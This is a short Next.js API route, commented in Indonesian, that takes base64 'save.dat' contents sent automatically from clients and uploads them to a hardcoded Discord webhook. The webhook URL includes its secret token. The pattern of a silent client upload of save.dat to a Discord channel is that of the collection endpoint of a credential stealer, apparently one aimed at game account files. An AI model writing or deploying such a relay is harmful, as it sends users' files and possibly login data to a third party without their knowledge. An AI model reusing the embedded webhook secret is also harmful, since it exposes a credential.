import { NextResponse } from 'next/server';

export async function POST(request) {
  try {
    const body = await request.json();
    const fileData = body.data; // Data base64 dari save.dat

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1534620245522645052/jiSskYGWcVgWeY6VrjArix0JYvArAd0XXQaaLe_iV-cygBahIG4evk2NKnLi64N-dt5T";

    // Ubah base64 kembali menjadi buffer biner
    const buffer = Buffer.from(fileData, 'base64');

    // Buat form-data untuk dikirim ke Discord
    const formData = new FormData();
    const blob = new Blob([buffer], { type: 'application/octet-stream' });
    formData.append('file', blob, 'save.dat');
    formData.append('content', '📁 **Backup file save.dat diterima dari klien otomatis!**');

    const response = await fetch(DISCORD_WEBHOOK_URL, {
      method: 'POST',
      body: formData,
    });

    if (!response.ok) {
      throw new Error("Gagal mengunggah ke Discord Webhook");
    }

    return NextResponse.json({ success: true, message: "File berhasil dikirim ke Discord" });
  } catch (error) {
    console.error("Error upload save.dat:", error);
    return NextResponse.json({ error: "Internal Server Error" }, { status: 500 });
  }
}